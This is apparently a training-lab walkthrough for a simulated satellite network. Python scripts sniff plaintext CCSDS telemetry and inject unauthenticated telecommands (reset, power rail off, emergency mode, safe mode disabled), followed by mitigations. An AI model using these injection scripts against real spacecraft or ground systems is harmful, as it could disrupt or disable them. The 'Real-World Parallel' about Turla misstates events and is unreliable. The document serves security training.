# 03: Satellite Alpha — Recon & Injection

> **Position:** a shell on `jump-host` (satnet `172.28.2.5`), your foothold on the satellite
> network. Target: `sat-alpha` at `172.28.2.10` — TM broadcast on `172.28.2.255:7000`, TC uplink
> on `172.28.2.10:7001`.

## Objective

Sniff `sat-alpha`'s **plaintext** telemetry, then inject **unauthenticated** telecommands to
prove it accepts commands from any source on the network.

---

## Background

`sat-alpha` is the legacy node: it transmits CCSDS telemetry in the clear and accepts
telecommands with no authentication, no source check, and no sequence validation — exactly like
ORBITAL-EXPLOIT's ISS. CCSDS UDP does not traverse your TCP SOCKS pivot, so you run this from
the jump-host foothold, which is actually on `satnet`. The toolkit is shipped at `/opt/ccsds.py`
(or `scp ~/ccsds.py ops_svc@172.28.1.10:/tmp/` from Kali). Plain UDP sockets are enough — no raw
sockets, no scapy.

```bash
ops_svc@jump-host:~$ cd /opt        # ccsds.py is here
```

---

## Steps

### 1. Sniff plaintext telemetry

```bash
python3 - <<'EOF'
import socket
from ccsds import decode_tm
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("0.0.0.0", 7000))          # alpha broadcasts here on satnet
for _ in range(6):
    raw, src = s.recvfrom(4096)
    d = decode_tm(raw)
    print(src[0], d.get("sat"), d.get("stream"), {k: d[k] for k in d if k in
          ("mode_name","battery_soc","lat","lon","alt")})
EOF
```
```
172.28.2.10 alpha HK  {'mode_name': 'NOMINAL', 'battery_soc': 87}
172.28.2.10 alpha POS {'lat': 44.7, 'lon': -139.6, 'alt': 399.4}
172.28.2.10 alpha ATT {}
...
```

Telemetry is readable with no key. `decode_tm` reads the APID and tells you it is `alpha`.

### 2. Confirm the TC uplink takes orders from anyone

Send a `RESET` (`0x03`, no args) straight at the uplink:

```bash
python3 - <<'EOF'
import socket
from ccsds import build_tc
TARGET = ("172.28.2.10", 7001)
pkt = build_tc(seq=1, fn_code=0x03)        # RESET
socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(pkt, TARGET)
print("sent RESET:", pkt.hex())
EOF
```

Watch `fleet-ops` (http://localhost:8080) → alpha console and the event log: a `RESET` lands,
no credentials involved.

### 3. Drive it — cut a power rail, force EMERGENCY

```bash
python3 - <<'EOF'
import socket
from ccsds import build_tc
T = ("172.28.2.10", 7001)
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.sendto(build_tc(2, 0x01, bytes([0, 0])), T)   # SWITCH_POWER rail 0 OFF
s.sendto(build_tc(3, 0x02, bytes([2])),     T)   # SET_MODE EMERGENCY
s.sendto(build_tc(4, 0x05),                 T)   # DISABLE_SAFE_MODE
print("sent power-off + emergency + disable-safe")
EOF
```

On the dashboard: alpha's rail 0 tile flashes OFF, its mode badge flips to EMERGENCY, battery
SOC begins to drain faster — all from an unauthenticated foothold. Restore it any time with a
`RESET` (step 2) or from the dashboard.

---

## Vulnerability

- **No downlink confidentiality:** telemetry is plaintext; anyone on the segment reads full
  spacecraft state.
- **No command authentication:** the TC uplink executes any well-formed CCSDS packet from any
  source — no signature, no source allow-list, no replay/sequence check.

## Mitigation

| Control | Standard |
|---|---|
| Command authentication | HMAC-SHA256 per packet (CCSDS SDLS) |
| Downlink encryption | Encrypt TM payloads (CCSDS SDLS) |
| Source allow-list | Accept TC only from registered ground stations |
| Sequence/replay window | Reject out-of-window sequence counters; rate-limit |

## Real-World Parallel

**Turla APT (2015):** operators injected uplink commands to commercial VSAT satellites simply by
transmitting valid-format commands on the right band — no authentication required.

## Next Step

→ [04_key_recovery_and_fleet_reuse.md](04_key_recovery_and_fleet_reuse.md): dump alpha's
firmware memory, recover the key passphrase, and derive the key the whole fleet shares.
